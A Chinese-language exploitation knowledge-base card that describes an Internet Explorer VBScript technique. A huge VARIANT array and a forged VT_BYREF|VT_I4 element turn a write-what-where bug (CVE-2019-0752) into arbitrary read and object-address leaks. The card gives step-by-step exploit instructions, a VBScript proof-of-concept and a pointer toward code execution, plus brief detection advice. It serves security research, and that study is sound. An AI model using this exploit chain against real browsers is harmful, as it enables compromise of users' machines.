---
id: binary-pwn-browser-ie-write-what-where-to-arbitrary-read-variant-array-vt-byref
title: IE VBScript 只有任意写无泄漏时的任意读构造：超大 VARIANT 数组覆盖固定地址并写入 VT_BYREF|VT_I4 伪造元素，相邻 VT_DISPATCH 元素泄漏对象地址
type: scenario
domain: binary
path: binary/pwn/browser
technique: ie-vbscript-variant-array-vt-byref-write-to-read
tags:
- browser
- ie
- vbscript
- variant
- arbitrary-read
- write-what-where
- addrof
- windows
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1306
  verified_at: '2026-12-15T19:29:27+08:00'
  notes: 已对照原文全文及图04-07、图12完整exp核对：Dim ar1(&h30000000)、固定地址0x28281000、VT_BYREF|VT_I4=0x4003、Step &h100 找 gremlin、WriteInt32With3ByteZeroTrailer 逐字节写、ReadInt32/LeakAddressOfObject(addressOfGremlin+&h18) 与原文一致；未实机复现。
url: /docs/binary/pwn/browser/binary-pwn-browser-ie-write-what-where-to-arbitrary-read-variant-array-vt-byref/
draft: false
kb_aliases:
- VARIANT 数组任意读
- VT_BYREF|VT_I4 伪造元素
- gremlin 数组元素
- 任意写转任意读
- 无泄漏 write-what-where 升级
- VBScript addrof
- 大数组覆盖固定地址
---

## 一句话结论

当漏洞只给 write-what-where（不能读、无信息泄漏）时，在 VBScript 里 `Dim ar1(&h30000000)` 分配一个横跨常量地址 0x28281000 的超大 VARIANT 数组，向该固定地址写入 `0x4003`（VT_BYREF|VT_I4）把落在该地址的数组元素伪造成「按引用整型」；再用受限写把目标地址写进该元素的数据区，读 `ar1(该下标)` 就是对目标地址解引用得 4 字节读。把对象放进相邻元素（VT_DISPATCH）即可读出对象指针（addrof）。

## 原理

- **大数组覆盖固定地址**：VBScript 数组元素是 16 字节 VARIANT，`Dim ar1(&h30000000)` 分配一段很长的连续 VARIANT 缓冲（原文称总长 0x30000000 字节级），从干净进程启动时总能覆盖常量地址 0x28281000。数组起始地址落点受约束（页边界对齐），VARIANT 大小 0x10 整除 0x1000，所以 0x28281000 一定落在某个 VARIANT 元素的**开头**而不会落在元素中间；正是靠这一点才能直接改元素类型。
- **伪造 BYREF 元素**：数组初始全 0（VT_EMPTY）。用写原语向 0x28281000 写 0x4003（VT_BYREF | VT_I4），该元素的类型字段变成 BYREF 整型——数据区（元素起始 +8，即 0x28281008）被当成 `int*` 指针，读 `ar1(i)` 就是对指针解引用读 4 字节。
- **定位被改元素（gremlin）**：因为元素 0x10、起点受对齐约束，被改元素下标必是 0x100 的倍数，按 Step &h100 遍历 `Not IsEmpty(ar1(i))` 即可找到（通常 1 秒内），原文把该下标叫 `gremlin`。
- **受限写拼任意指针**：写原语一次只能写 ≤ 0x001767dd 的 DWORD，所以 `WriteInt32With3ByteZeroTrailer(addr, val)` 把值拆成 4 个字节逐字节写 `TriggerWrite addr+i, byte`；每次 TriggerWrite 写的是 DWORD，会把后 3 字节清零，因此 4 次写完后目标 DWORD 正确、且其后 3 字节为 0。写到 `addressOfGremlin+8` 时，补零落在元素内未使用的 4 字节字段（+0xc 起），无害。
- **读/写原语**：`ReadInt32(addr)` = 把 addr 写进 gremlin 的指针字段（`addressOfGremlin+8`）后返回 `ar1(gremlin)`。
- **addrof（泄漏对象地址）**：`Set ar1(gremlin+1) = obj` 后，0x28281010 处元素变 VT_DISPATCH，对象的 IDispatch 指针存在该元素数据区 +8 = 0x28281018；把 gremlin 的 BYREF 指针设为 0x28281018，`ar1(gremlin)` 就返回这个指针，即任意对象的地址。
- **典型用法**：把只有 write-what-where 的原语（如 IE8 IDispatchEx 快速路径类型混淆 CVE-2019-0752 的 scrollLeft 原语）升级成完整任意读和对象地址泄漏，无需任何前置信息泄漏/ASLR 绕过。

## 触发条件

- 有一个可控的固定地址写原语，且写入值受限（可拆字节写，如 ≤ 0x001767dd 的 scrollLeft 原语）；
- 32 位 IE 进程、VBScript 可用（`Dim` 大数组、`IsEmpty`、`Set` 默认属性等），固定地址 0x28281000 落在超大数组缓冲内（从干净进程开始最可靠）；
- 内存布局基本不受其它分配干扰（原文强调从原始进程开始完全可靠）。

## 利用步骤

1. `Dim ar1(&h30000000)`，`addressOfGremlin = &h28281000`。
2. 用写原语 `TriggerWrite addressOfGremlin, &h4003`，把该固定地址处 VARIANT 类型改为 VT_BYREF|VT_I4。
3. 以步长 &h100 扫描 `ar1(i)` 找第一个非 Empty 元素 → 得 gremlin 下标。
4. 定义 `WriteInt32With3ByteZeroTrailer`（逐字节写 + 高 3 字节清零）和 `ReadInt32(addr)`（把 addr 写入 addressOfGremlin+8，返回 ar1(gremlin)）。
5. 定义 `LeakAddressOfObject(obj)`：`Set ar1(gremlin+1) = obj`，`ReadInt32(addressOfGremlin+&h18)` 读出对象指针。
6. 用任意读泄漏 vtable/模块基址（例如读 Scripting.Dictionary 的 vtable 再算 scrrun/kernel32 基址），进入后续代码执行阶段。

## PoC

```vbscript
Dim ar1(&h30000000)
Dim gremlin
addressOfGremlin = &h28281000

' 把固定地址处的数组元素伪造成 VT_BYREF | VT_I4（0x4003）
TriggerWrite addressOfGremlin, &h4003

For i = ((addressOfGremlin - &h20) / &h10) Mod &h100 To UBound(ar1) Step &h100
  If Not IsEmpty(ar1(i)) Then
    gremlin = i
    Exit For
  End If
Next

Function ReadInt32(addr)
  WriteInt32With3ByteZeroTrailer addressOfGremlin + &h8, addr
  ReadInt32 = ar1(gremlin)
End Function

Function LeakAddressOfObject(obj)
  Set ar1(gremlin + 1) = obj
  LeakAddressOfObject = ReadInt32(addressOfGremlin + &h18)
End Function
```

其中 `TriggerWrite(where, val)` 是写原语的封装（`v1.scrollLeft = val` 后 `Set v1.scrollLeft = c`，`c` 的默认属性 Get 返回 `where`）；`WriteInt32With3ByteZeroTrailer` 按 `. AND &hff`、`\&h100 AND &hff`… 把 val 拆 4 字节各写一次。

## 变体与关联

- 同链卡：`binary-pwn-browser-ie-cve-2019-0752-idispatchex-putref-fastinvoke-scrollleft-write-what-where`（写原语出处）、`binary-pwn-browser-ie-com-object-command-string-fake-vtable-winexec-dispatch`（拿到任意读写后的下一步：伪造 vtable 调 WinExec）。
- 变体：BYREF 元素类型可换成其它 VARIANT 类型；addrof 之外也可让相邻元素存放任意带指针字段的结构以泄漏其它对象；其它「固定地址落在大数组内」的 VBScript 堆喷对象同理。
- 边界：无 VBScript 不可用；进程地址空间/位数不同或固定地址未落进未占用的数组区时扫不到 gremlin；大数组分配失败则失败；写原语不能按字节拆（写值固定）时无法拼出任意指针。

## 检测与防御

- 检测：页面创建 &h30000000 级 VBScript 数组并反复写固定地址、用 IsEmpty 扫描数组，是典型特征；崩溃常见于 vbscript 数组访问/解引用。
- 防御：修补提供写原语的漏洞；禁用 VBScript/IE；限制大块内存分配与堆喷（增强保护模式/AppContainer）；启用缓解技术提高固定地址可预测性的利用门槛。
